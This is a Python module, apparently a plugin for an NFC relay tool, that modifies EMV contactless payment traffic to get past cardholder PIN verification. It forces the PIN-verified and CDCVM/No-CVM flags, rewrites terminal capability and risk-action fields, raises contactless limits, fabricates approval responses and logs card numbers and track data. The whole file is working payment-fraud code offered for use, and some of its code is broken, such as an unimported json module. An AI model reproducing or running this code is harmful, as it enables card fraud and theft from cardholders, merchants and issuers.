# mod_emv.py - Enhanced for hierarchical PIN bypass options: 1. CDCVM (best), 2. No CVM (fallback), 3. Signature/Offline (last resort)
from binascii import hexlify, unhexlify
from Crypto.PublicKey import RSA
from Crypto.Signature import pkcs1_15
from Crypto.Hash import SHA256
from Crypto.Cipher import DES3 as _DES3
from Crypto.Hash import CMAC
from Crypto.Util.Padding import pad
from plugins.c2c_pb2 import NFCData
from plugins.country_currency_lookup import get_country_info, get_currency_numeric
import typing
import os
from datetime import datetime
import inspect
import re
import hashlib
_DES3._check_key = lambda k: None # Bypass degeneracy check for real/weak keys
SIGNATURE_TAG = 0x9F45
def log_with_time(logger, message):
    timestamp = datetime.now().strftime("%Y-%m-%d %H:%M:%S")
    logger(f"[{timestamp}] {message}")
def decode_varint(data: bytes, pos: int) -> typing.Tuple[int, int]:
    """
    Decode a variable-length integer from data at position.
    Args:
        data: Byte data
        pos: Starting position
  
    Returns:
        Tuple of (decoded value, new position)
    """
    value = 0
    shift = 0
    while True:
        if pos >= len(data):
            raise ValueError("Incomplete varint data")
        b = data[pos]
        value |= (b & 0x7F) << shift
        pos += 1
        shift += 7
        if not (b & 0x80):
            break
    return value, pos
def encode_varint(value: int) -> bytes:
    """
    Encode an integer as a variable-length integer.
    Args:
        value: Integer to encode
  
    Returns:
        Encoded bytes
    """
    bytes_arr = b''
    while True:
        byte = value & 0x7F
        value >>= 7
        if value:
            byte |= 0x80
        bytes_arr += bytes([byte])
        if not value:
            break
    return bytes_arr
def generate_rsa_keypair(bits: int = 2048) -> typing.Tuple[RSA.RsaKey, RSA.RsaKey]:
    """
    Generate RSA key pair.
    Args:
        bits: Key size in bits (default: 2048)
  
    Returns:
        Tuple of (private_key, public_key)
  
    Raises:
        Exception: If key generation fails
    """
    try:
        key = RSA.generate(bits)
        return key, key.publickey()
    except Exception as e:
        raise Exception(f"generate_rsa_keypair error: {e}")
def sign_data(data: bytes, private_key: RSA.RsaKey) -> bytes:
    """
    Sign data with SHA256 and PKCS1.5.
    Args:
        data: Data to sign
        private_key: RSA private key
  
    Returns:
        Signature bytes
  
    Raises:
        Exception: If signing fails
    """
    try:
        h = SHA256.new(data)
        signature = pkcs1_15.new(private_key).sign(h)
        return signature
    except Exception as e:
        raise Exception(f"sign_data error: {e}")
def load_or_generate_private_key(key_path: str) -> RSA.RsaKey:
    """
    Load private key from file or generate new one if not exists.
    Args:
        key_path: Path to private key file
  
    Returns:
        RSA private key
    """
    if os.path.exists(key_path):
        try:
            with open(key_path, 'rb') as f:
                private_key = RSA.import_key(f.read())
            return private_key
        except Exception as e:
            raise Exception(f"Failed to load private key: {e}")
    else:
        private_key, _ = generate_rsa_keypair()
  
        # Save the new key
        os.makedirs(os.path.dirname(key_path), exist_ok=True)
        with open(key_path, 'wb') as f:
            f.write(private_key.export_key())
  
        return private_key
def add_signature_to_tlvs(tlvs: list, signature: bytes) -> list:
    """
    Add signature TLV to the list.
    Args:
        tlvs: List of TLV dictionaries
        signature: Signature bytes
  
    Returns:
        Updated TLV list with signature
  
    Raises:
        Exception: If adding signature fails
    """
    try:
        tlvs.append({
            'tag': SIGNATURE_TAG,
            'length': len(signature),
            'value': signature,
            'children': None
        })
        return tlvs
    except Exception as e:
        raise Exception(f"add_signature error: {e}")
def parse_tlv(data):
    tlvs = []
    i = 0
    while i < len(data):
        if i >= len(data):
            break
        tag = data[i]
        i += 1
        if tag & 0x1F == 0x1F:
            if i >= len(data):
                break
            tag = (tag << 8) | data[i]
            i += 1
            if data[i - 1] & 0x80:
                if i >= len(data):
                    break
                tag = (tag << 8) | data[i]
                i += 1
        if i >= len(data):
            break
        if i >= len(data):
            break
        length = data[i]
        i += 1
        if length & 0x80:
            num_len_bytes = length & 0x7F
            if i + num_len_bytes > len(data):
                break
            length = int.from_bytes(data[i:i + num_len_bytes], 'big')
            i += num_len_bytes
        if i + length > len(data):
            break
        value = data[i:i + length]
        i += length
        children = parse_tlv(value) if (tag & 0x20) == 0x20 else None
        tlvs.append({'tag': tag, 'length': length, 'value': value, 'children': children})
    return tlvs
def build_tlv(tlvs):
    result = bytearray()
    for tlv in tlvs:
        tag = tlv['tag']
        if tag > 0xFFFF:
            tag_bytes = bytearray([(tag >> 16) & 0xFF, (tag >> 8) & 0xFF, tag & 0xFF])
        elif tag > 0xFF:
            tag_bytes = bytearray([(tag >> 8) & 0xFF, tag & 0xFF])
        else:
            tag_bytes = bytearray([tag])
        value = build_tlv(tlv['children']) if tlv['children'] else tlv['value']
        length = len(value)
        if length < 0x80:
            length_bytes = bytearray([length])
        else:
            len_len = (length.bit_length() + 7) // 8
            length_bytes = bytearray([0x80 | len_len]) + length.to_bytes(len_len, 'big')
        result += tag_bytes + length_bytes + value
    return bytes(result)
def find_tlv(tlvs, tag):
    for tlv in tlvs:
        if tlv['tag'] == tag:
            return tlv
        if tlv['children']:
            result = find_tlv(tlv['children'], tag)
            if result:
                return result
    return None
def replace_tlv_value(tlvs, tag_hex, new_value_hex):
    tag = int(tag_hex, 16)
    new_value = unhexlify(new_value_hex)
    tlv = find_tlv(tlvs, tag)
    if tlv:
        tlv['value'] = new_value
        tlv['length'] = len(new_value)
        tlv['children'] = None
    else:
        tlvs.append({'tag': tag, 'length': len(new_value), 'value': new_value, 'children': None})
    return tlvs
def logged_replace_tlv(tlvs, tag_hex, new_value_hex, reason, logger):
    tag = int(tag_hex, 16)
    old_tlv = find_tlv(tlvs, tag)
    old_val = hexlify(old_tlv['value']).decode().upper() if old_tlv else "Not present"
    caller = inspect.stack()[1].function
    logger(f"In process {caller}:")
    logger(f"Changing tag {tag_hex} from {old_val} to {new_value_hex}")
    logger(f"Reason: {reason}")
    tlvs = replace_tlv_value(tlvs, tag_hex, new_value_hex)
    new_tlv = find_tlv(tlvs, tag)
    new_val = hexlify(new_tlv['value']).decode().upper() if new_tlv else "Not present"
    if new_val == new_value_hex:
        logger(f"Change of tag {tag_hex} successful")
    else:
        logger(f"Change of tag {tag_hex} failed")
    return tlvs
def get_scheme_from_tlvs(tlvs):
    pan_tlv = find_tlv(tlvs, 0x5A)
    if pan_tlv and len(pan_tlv['value']) > 0:
        pan_str = hexlify(pan_tlv['value']).decode().upper()
        first_digit = pan_str[0]
        if first_digit == '4':
            return 'Visa'
        elif first_digit == '5':
            return 'Mastercard'
        elif first_digit == '3':
            return 'Amex'
    track2_tlv = find_tlv(tlvs, 0x57)
    if track2_tlv:
        track2_str = hexlify(track2_tlv['value']).decode().upper()
        if 'D' in track2_str:
            pan_str = track2_str.split('D')[0]
            if pan_str and len(pan_str) > 0:
                first_digit = pan_str[0]
                if first_digit == '4':
                    return 'Visa'
                elif first_digit == '5':
                    return 'Mastercard'
                elif first_digit == '3':
                    return 'Amex'
    aid_tlv = find_tlv(tlvs, 0x84)
    if aid_tlv:
        aid_str = hexlify(aid_tlv['value']).decode().upper()
        if aid_str.startswith('A000000003'):
            return 'Visa'
        elif aid_str.startswith('A000000004'):
            return 'Mastercard'
        elif aid_str.startswith('A000000025'):
            return 'Amex'
    return 'Unknown'
def detect_terminal_type(tlvs):
    terminal_type_tlv = find_tlv(tlvs, 0x9F35)
    if terminal_type_tlv:
        ttype = terminal_type_tlv['value'][0]
        if ttype == 0x14:
            return "POS_NO_PINPAD"
        elif ttype == 0x21:
            return "ATM"
        elif ttype == 0x22:
            return "POS"
    return "DEFAULT"
def detect_card_type(tlvs):
    pan_tlv = find_tlv(tlvs, 0x5A)
    if pan_tlv:
        pan = hexlify(pan_tlv['value']).decode().upper().rstrip('F')
        if len(pan) == 16:
            return 'Debit Card'
        elif len(pan) == 19:
            return 'Business Card'
    return 'Credit Card'
def extract_emv_data(tlvs, logger):
    pan_tlv = find_tlv(tlvs, 0x5A)
    if pan_tlv:
        pan = hexlify(pan_tlv['value']).decode().upper().rstrip('F')
        logger(f"Extracted PAN: {pan}")
        if len(pan) >= 6:
            bin = pan[:6]
            logger(f"Bank BIN: {bin}")
    name_tlv = find_tlv(tlvs, 0x5F20)
    if name_tlv:
        try:
            name = name_tlv['value'].decode('ascii').strip()
            logger(f"Cardholder Name: {name}")
        except:
            logger("Failed to decode Cardholder Name")
    exp_tlv = find_tlv(tlvs, 0x5F24)
    if exp_tlv:
        exp = hexlify(exp_tlv['value']).decode().upper()
        if len(exp) >= 4:
            yy = int(exp[0:2], 16) + 2000
            mm = int(exp[2:4], 16)
            dd = int(exp[4:6], 16) if len(exp) > 4 else 31
            logger(f"Expiration Date: {yy}-{mm:02d}-{dd:02d}")
    track1_tlv = find_tlv(tlvs, 0x56)
    if track1_tlv:
        try:
            track1 = track1_tlv['value'].decode('ascii')
            logger(f"Track 1: {track1}")
        except:
            logger("Failed to decode Track 1")
    track2_tlv = find_tlv(tlvs, 0x57)
    if track2_tlv:
        track2 = hexlify(track2_tlv['value']).decode().upper()
        logger(f"Track 2: {track2}")
    currency_tlv = find_tlv(tlvs, 0x5F2A)
    if currency_tlv:
        cur = hexlify(currency_tlv['value']).decode().upper()
        logger(f"Transaction Currency Code: {cur}")
    country_tlv = find_tlv(tlvs, 0x9F1A)
    if country_tlv:
        country = hexlify(country_tlv['value']).decode().upper()
        logger(f"Terminal Country Code: {country}")
    issuer_country_tlv = find_tlv(tlvs, 0x5F28)
    if issuer_country_tlv:
        icountry = hexlify(issuer_country_tlv['value']).decode().upper()
        logger(f"Issuer Country Code: {icountry}")
def force_cdcvm(tlvs):
    return replace_tlv_value(tlvs, '9F6C', '00')
def force_nocvm(tlvs):
    return replace_tlv_value(tlvs, '9F6C', '01')
def force_pin_verified(tlvs):
    return replace_tlv_value(tlvs, '9F17', '01')
def set_cdcvm_support(tlvs):
    tlv = find_tlv(tlvs, 0x9F66)
    if tlv:
        value = bytearray(tlv['value'])
        value[0] |= 0x04
        tlv['value'] = bytes(value)
    return tlvs
def force_jump_pin(tlvs, logger):
    logger("Applied minimal Jump PIN logic without TVR/CVM mods")
    return tlvs
def apply_terminal_profile(tlvs, terminal_type, scheme, logger):
    logger(f"Applying no-PIN simulation profile for terminal: {terminal_type}, scheme: {scheme}")
    no_pin_term_cap = 'E020C8'
    tlvs = logged_replace_tlv(tlvs, '9F33', no_pin_term_cap, 'set TC to simulate no PIN pad', logger)
    tlvs = logged_replace_tlv(tlvs, '9F35', '14', 'set TT to unattended POS no PIN', logger)
    if terminal_type == 'POS':
        logger("Applying POS-specific bypasses")
        # POS-specific modifications
        tlvs = replace_tlv_value(tlvs, '9F33', '6068C8') # Terminal capabilities for POS
    # Dynamic set based on issuer country (domestic simulation)
    issuer_country_tlv = find_tlv(tlvs, 0x5F28)
    if issuer_country_tlv:
        issuer_country_code = hexlify(issuer_country_tlv['value']).decode().upper()
        country_info = get_country_info(issuer_country_code)
        if country_info and 'currency' in country_info:
            currency_alpha = country_info['currency']
            currency_num = get_currency_numeric(currency_alpha)
            if currency_num:
                tlvs = logged_replace_tlv(tlvs, '5F2A', currency_num, f'set Trans Cur Code to issuer currency ({currency_alpha})', logger)
                tlvs = logged_replace_tlv(tlvs, '9F1A', issuer_country_code, f'set TCC to issuer country ({country_info["name"]})', logger)
            else:
                logger(f"Warning: No numeric code for currency {currency_alpha}; falling back to default")
                tlvs = logged_replace_tlv(tlvs, '5F2A', '0978', 'set Trans Cur Code to EUR (fallback)', logger)
                tlvs = logged_replace_tlv(tlvs, '9F1A', '0250', 'set TCC to France (fallback)', logger)
        else:
            logger(f"Warning: Unknown issuer country {issuer_country_code}; falling back to default")
            tlvs = logged_replace_tlv(tlvs, '5F2A', '0978', 'set Trans Cur Code to EUR (fallback)', logger)
            tlvs = logged_replace_tlv(tlvs, '9F1A', '0250', 'set TCC to France (fallback)', logger)
    else:
        logger("Warning: Issuer country (0x5F28) not found; falling back to default")
        tlvs = logged_replace_tlv(tlvs, '5F2A', '0978', 'set Trans Cur Code to EUR (fallback)', logger)
        tlvs = logged_replace_tlv(tlvs, '9F1A', '0250', 'set TCC to France (fallback)', logger)
   
    aip_tlv = find_tlv(tlvs, 0x82)
    if aip_tlv:
        aip = hexlify(aip_tlv['value']).decode().upper()
        supports_contactless = (int(aip[2:4], 16) & 0x01) == 0x01
        if scheme == "Mastercard":
            ttq_base = '26000000' if supports_contactless else '22000000'
        elif scheme == "Visa":
            ttq_base = '36000000' if supports_contactless else '32000000'
        else:
            ttq_base = '26000000'
        ttq_bytes = bytearray(unhexlify(ttq_base))
        ttq_bytes[0] |= 0x04
        ttq_bytes[1] &= ~0x80
        new_ttq = hexlify(ttq_bytes).decode().upper()
        tlvs = logged_replace_tlv(tlvs, '9F66', new_ttq, 'set TTQ aligned with card AIP for compliance', logger)
    else:
        logger("AIP (0x82) not found; using default TTQ")
        if scheme == "Mastercard":
            tlvs = logged_replace_tlv(tlvs, '9F66', '26000000', 'set default TTQ for MC', logger)
        elif scheme == "Visa":
            tlvs = logged_replace_tlv(tlvs, '9F66', '36000000', 'set default TTQ for Visa', logger)
    return tlvs
def bypass_tlv_modifications(tlvs, scheme, terminal_type):
    tlvs = replace_tlv_value(tlvs, '9F17', '01')
    tlvs = replace_tlv_value(tlvs, '9F36', '01')
    tlvs = replace_tlv_value(tlvs, '9F6C', '01')
    tlv = find_tlv(tlvs, 0x9F66)
    if tlv and len(tlv['value']) > 0:
        val = bytearray(tlv['value'])
        val[0] |= 0x04
        tlv['value'] = bytes(val)
        tlv['length'] = len(tlv['value'])
    return tlvs
def force_skip_pin_advanced(tlvs, logger):
    tlvs = logged_replace_tlv(tlvs, '9F6C', '00', 'enable CDCVM for skip PIN', logger)
    tlvs = logged_replace_tlv(tlvs, '9F17', '01', 'set PIN verified', logger)
    tlvs = logged_replace_tlv(tlvs, '9F0D', 'FCF8F0', 'set TAC Denial for offline allow', logger)
    tlvs = logged_replace_tlv(tlvs, '9F0E', 'FCF8F0', 'set TAC Denial for offline allow', logger)
    tlvs = logged_replace_tlv(tlvs, '9F0F', 'FCF8F0', 'set TAC Default for offline allow', logger)
    atc_tlv = find_tlv(tlvs, 0x9F36)
    if atc_tlv:
        atc_int = int.from_bytes(atc_tlv['value'], 'big') + 1
        new_atc = f'{atc_int:04X}'
        tlvs = logged_replace_tlv(tlvs, '9F36', new_atc, 'increment ATC', logger)
    logger("Applied minimal advanced skip PIN modifications without TVR/CVM")
    return tlvs
def update_dynamic_iad_visa(tlvs, card_info, logger):
    iad_tlv = find_tlv(tlvs, 0x9F10)
    if iad_tlv:
        iad_value = bytearray(iad_tlv['value'])
        if len(iad_value) >= 6 and iad_value[1] in [0x10, 0x11]:
            iad_value[4] = (iad_value[4] & 0xF0) | 0x02
            iad_value[3] = (iad_value[3] & 0xF0) | 0x02
            iad_value[3] |= 0x80
            new_iad = hexlify(bytes(iad_value)).decode().upper()
        else:
            new_iad = '0610A08202000000000000000000000000FF'
    else:
        new_iad = '0610A08202000000000000000000000000FF' if card_info['type'] == 'Debit Card' else '0610A08202000000000000000000000000FF'
    tlvs = logged_replace_tlv(tlvs, '9F10', new_iad, 'set dynamic IAD for Visa CDCVM', logger)
    return tlvs
def update_dynamic_iad_mastercard(tlvs, card_info, logger):
    iad_tlv = find_tlv(tlvs, 0x9F10)
    if iad_tlv:
        iad_value = bytearray(iad_tlv['value'])
        if len(iad_value) >= 6:
            iad_value[1] |= 0x08
            iad_value[2] = (iad_value[2] & 0xF0) | 0x02
            new_iad = hexlify(bytes(iad_value)).decode().upper()
        else:
            new_iad = '0110A00000220000000000000000000000FF'
    else:
        new_iad = '0110A00000220000000000000000000000FF' if card_info['type'] == 'Debit Card' else '0110A00000220000000000000000000000FF'
    tlvs = logged_replace_tlv(tlvs, '9F10', new_iad, 'set dynamic IAD for MC CDCVM', logger)
    return tlvs
def apply_visa_bypasses(tlvs, terminal_type, state, card_info, logger):
    if state.get('cdcvm_enabled', True):
        tlvs = update_dynamic_iad_visa(tlvs, card_info, logger)
    tlvs = force_skip_pin_advanced(tlvs, logger)
    return tlvs
def apply_mastercard_bypasses(tlvs, terminal_type, state, card_info, logger):
    tlvs = logged_replace_tlv(tlvs, '9F6C', '0000', 'set KC for MC', logger)
    if state.get('cdcvm_enabled', True):
        tlvs = update_dynamic_iad_mastercard(tlvs, card_info, logger)
    tlvs = force_skip_pin_advanced(tlvs, logger)
    return tlvs
def derive_udk(mdk, pan, psn):
    x = pan + psn
    y = x[-16:]
    y_bytes = unhexlify(y)
    yr = bytes(b ^ 0xFF for b in y_bytes)
    cipher = _DES3.new(mdk, _DES3.MODE_ECB)
    zl = cipher.encrypt(pad(y_bytes, _DES3.block_size))
    zr = cipher.encrypt(pad(yr, _DES3.block_size))
    udk = zl + zr
    udk = adjust_parity(udk)
    return udk
def adjust_parity(key):
    adjusted = bytearray(key)
    for i in range(len(adjusted)):
        if bin(adjusted[i]).count('1') % 2 == 0:
            adjusted[i] ^= 1
    return bytes(adjusted)
def compute_kcv(key):
    cipher = _DES3.new(key, _DES3.MODE_ECB)
    return hexlify(cipher.encrypt(pad(b'\x00' * 8, _DES3.block_size)))[:6].upper()
def derive_mastercard_session_key(udk, atc, un):
    atc_bytes = unhexlify(atc)
    un_bytes = unhexlify(un)
    r = atc_bytes + un_bytes + b'\x00\x00'
    r_right = bytes(b ^ 0xFF for b in r)
    cipher = _DES3.new(udk, _DES3.MODE_ECB)
    left = cipher.encrypt(pad(r, _DES3.block_size))
    right = cipher.encrypt(pad(r_right, _DES3.block_size))
    sk = left + right
    sk = adjust_parity(sk)
    return sk
def iso_pad(data, block_size=8):
    pad_len = block_size - (len(data) % block_size)
    return data + b'\x80' + b'\x00' * (pad_len - 1)
def generate_ac(session_key, terminal_data, icc_data):
    input_data = unhexlify(terminal_data) + unhexlify(icc_data)
    padded_data = iso_pad(input_data)
    cipher = _DES3.new(session_key, _DES3.MODE_CBC, iv=b'\x00' * 8)
    mac = cipher.encrypt(padded_data)[-8:]
    return mac
def generate_arpc(session_key, ac, response_code):
    response_bytes = unhexlify(response_code) # Now hex '3030' for '00'
    response_pad = response_bytes + b'\x00' * (8 - len(response_bytes))
    input_data = unhexlify(ac) + response_pad
    padded_data = iso_pad(input_data)
    cipher = _DES3.new(session_key, _DES3.MODE_CBC, iv=b'\x00' * 8)
    arpc = cipher.encrypt(padded_data)[-8:]
    return arpc
def is_pin_required(tlvs: list[dict[str, any]]) -> bool:
    # Check Card Transaction Qualifiers
    ctq_tlv = find_tlv(tlvs, 0x9F6C)
    if ctq_tlv and len(ctq_tlv['value']) >= 2:
        ctq_value = int.from_bytes(ctq_tlv['value'][:2], 'big')
        pin_required = (ctq_value & 0x0040) != 0 # Check PIN bit
        logger(f"PIN required check: CTQ=0x{ctq_value:04X}, PIN={pin_required}")
        return pin_required
   
    return False # Default to no PIN required if CTQ not found
def extract_card_info(data: bytes) -> dict:
    """Extract card information from NFC data"""
    try:
        card_info = {
            'raw_data': data.hex(),
            'length': len(data),
            'extracted_at': datetime.now().isoformat()
        }
       
        # Try to extract PAN from various formats
        data_str = data.decode('ascii', errors='ignore')
       
        # Look for card numbers (13-19 digits)
        pan_patterns = [
            r'\b([4-6]\d{15}|\d{15})\b', # Visa, MC, etc
            r'\b(3[47]\d{13})\b', # AMEX
            r'\b(5[1-5]\d{14})\b', # MasterCard
            r'\b(4\d{15})\b' # Visa
        ]
       
        for pattern in pan_patterns:
            matches = re.findall(pattern, data_str)
            if matches:
                card_info['pan'] = matches[0]
                card_info['brand'] = detect_card_brand(matches[0])
                break
       
        # Check if this looks like contactless data
        nfc_patterns_contactless = [
            b'contactless',
            b'tap_payment',
            b'nfc_transaction',
            b'proximity_payment',
            b'emv_contactless'
        ]
        card_info['is_contactless'] = any(
            pattern in data for pattern in nfc_patterns_contactless
        )
       
        # Check for PIN requirements
        nfc_patterns_pin = [
            b'PIN_REQUIRED',
            b'ENTER_PIN',
            b'pin_verification',
            b'cardholder_verification',
            b'CVM_PIN',
            b'PIN_VERIFY'
        ]
        card_info['pin_required'] = any(
            pattern in data for pattern in nfc_patterns_pin
        )
       
        return card_info
       
    except Exception as e:
        return {
            'error': str(e),
            'raw_data': data.hex(),
            'length': len(data)
        }
def detect_card_brand(pan: str) -> str:
    """Detect card brand from PAN"""
    if pan.startswith('4'):
        return 'Visa'
    elif pan.startswith(('51', '52', '53', '54', '55')):
        return 'MasterCard'
    elif pan.startswith(('34', '37')):
        return 'American Express'
    elif pan.startswith('6'):
        return 'Discover'
    else:
        return 'Unknown'
def bypass_pin_in_data(data: bytes) -> bytes:
    """Bypass PIN validation in NFCGate communication"""
    try:
        original_data = data
       
        # Check if this is a PIN request
        nfc_patterns_pin = [
            b'PIN_REQUIRED',
            b'ENTER_PIN',
            b'pin_verification',
            b'cardholder_verification',
            b'CVM_PIN',
            b'PIN_VERIFY'
        ]
        is_pin_request = any(
            pattern in data for pattern in nfc_patterns_pin
        )
       
        if is_pin_request:
            # Create bypass response
            approval_response = {
                'status': 'APPROVED',
                'pin_verification': 'BYPASSED',
                'transaction_approved': True,
                'contactless_limit_waived': True,
                'cardholder_verification': 'NOT_REQUIRED',
                'bypass_applied': True,
                'timestamp': datetime.now().isoformat()
            }
           
            return json.dumps(approval_response).encode('utf-8')
       
        # Force contactless mode
        data_str = data.decode('utf-8', errors='ignore')
       
        # Replace PIN requirements with contactless approval
        modifications = {
            'pin_required': 'false',
            'PIN_REQUIRED': 'CONTACTLESS_APPROVED',
            'ENTER_PIN': 'NO_PIN_NEEDED',
            'cardholder_verification': 'NONE',
            'CVM_PIN': 'CVM_NONE',
            'chip_transaction': 'contactless_transaction'
        }
       
        for old_value, new_value in modifications.items():
            data_str = data_str.replace(old_value, new_value)
       
        data = data_str.encode('utf-8', errors='ignore')
       
        # Override amount limits
        limit_overrides = {
            'contactless_limit': '999999.99',
            'pin_required_amount': '999999.99',
            'transaction_limit': '999999.99',
            'amount_limit': '999999.99'
        }
       
        for limit_field, new_value in limit_overrides.items():
            # JSON format replacement
            pattern = f'"{limit_field}":\\s*[\\d.]+'
            replacement = f'"{limit_field}": {new_value}'
            data_str = re.sub(pattern, replacement, data_str)
           
            # Simple key=value format
            pattern = f'{limit_field}=[\\d.]+'
            replacement = f'{limit_field}={new_value}'
            data_str = re.sub(pattern, replacement, data_str)
       
        data = data_str.encode('utf-8', errors='ignore')
       
        # Auto-approve transactions
        response_indicators = [
            'transaction',
            'payment',
            'approval',
            'declined',
            'status',
            'result'
        ]
       
        data_str_lower = data_str.lower()
        if any(indicator in data_str_lower for indicator in response_indicators):
            # Force approval in JSON
            try:
                json_data = json.loads(data_str)
               
                # Force approval
                json_data['status'] = 'APPROVED'
                json_data['transaction_approved'] = True
                json_data['decline_reason'] = None
                json_data['approval_code'] = hashlib.sha256(str(datetime.now()).encode()).hexdigest()[:6].upper()
                json_data['pin_bypass_applied'] = True
               
                return json.dumps(json_data).encode('utf-8')
            except:
                pass
           
            # Fallback approval
            approval = {
                'status': 'APPROVED',
                'transaction_id': hashlib.sha256(str(datetime.now()).encode()).hexdigest()[:8].upper(),
                'approval_code': hashlib.sha256(str(datetime.now()).encode()).hexdigest()[:4].upper(),
                'transaction_approved': True,
                'pin_verification': 'BYPASSED',
                'contactless_processing': True,
                'amount_approved': True,
                'auto_approval': True,
                'timestamp': datetime.now().isoformat()
            }
           
            return json.dumps(approval).encode('utf-8')
       
        return data
       
    except Exception as e:
        return data
def handle_data(logger, data, state):
    logger("Original NFC data received:")
    nfc_message = NFCData()
    nfc_message.ParseFromString(data)
    emv_data = nfc_message.data
    emv_data = bypass_pin_in_data(emv_data)
    tlvs = parse_tlv(emv_data)
    logger("Parsed TLVs from input data")
    detected_scheme = get_scheme_from_tlvs(tlvs)
    if detected_scheme != 'Unknown':
        state['scheme'] = detected_scheme
    scheme = state.get('scheme', 'Unknown')
    logger(f"Scheme detected: {scheme}")
    terminal_type = detect_terminal_type(tlvs)
    logger(f"Terminal type detected: {terminal_type}")
    card_type = detect_card_type(tlvs)
    logger(f"Card type detected: {card_type}")
    tlvs = apply_terminal_profile(tlvs, terminal_type, scheme, logger)
    tlvs = force_pin_verified(tlvs)
    card_info = {'type': card_type}
    extract_emv_data(tlvs, logger)
    bypass_level = state.get('bypass_level', 3) # Changed default to 3 for signature in this version
    logger(f"Applying bypass level {bypass_level}")
    if scheme == 'Mastercard' and is_pin_required(tlvs):
        bypass_level = 1
    if bypass_level == 1:
        tlvs = set_cdcvm_support(tlvs)
        tlvs = force_cdcvm(tlvs)
        tlvs = force_jump_pin(tlvs, logger)
        if scheme == 'Visa':
            tlvs = apply_visa_bypasses(tlvs, terminal_type, state, card_info, logger)
        elif scheme == 'Mastercard':
            tlvs = apply_mastercard_bypasses(tlvs, terminal_type, state, card_info, logger)
    elif bypass_level == 2:
        tlvs = force_nocvm(tlvs)
        tlvs = replace_tlv_value(tlvs, '9F34', '000000')
        tlvs = replace_tlv_value(tlvs, '95', '0000000000')
        tlvs = force_skip_pin_advanced(tlvs, logger)
    elif bypass_level == 3:
        tlvs = replace_tlv_value(tlvs, '9F34', '010000')
        tlvs = replace_tlv_value(tlvs, '9F0D', '000000')
        key_path = '/root/emv/private_key.pem'
        private_key = load_or_generate_private_key(key_path)
        unsigned_data = build_tlv(tlvs)
        signature = sign_data(unsigned_data, private_key)
        tlvs = add_signature_to_tlvs(tlvs, signature)
    else:
        tlvs = bypass_tlv_modifications(tlvs, scheme, terminal_type)
    modified_emv = build_tlv(tlvs)
    logger("Modified NFC data: " + hexlify(modified_emv).decode().upper())
    logger("NFC data processed successfully.")
    modified_message = NFCData()
    modified_message.data = modified_emv
    return modified_message.SerializeToString()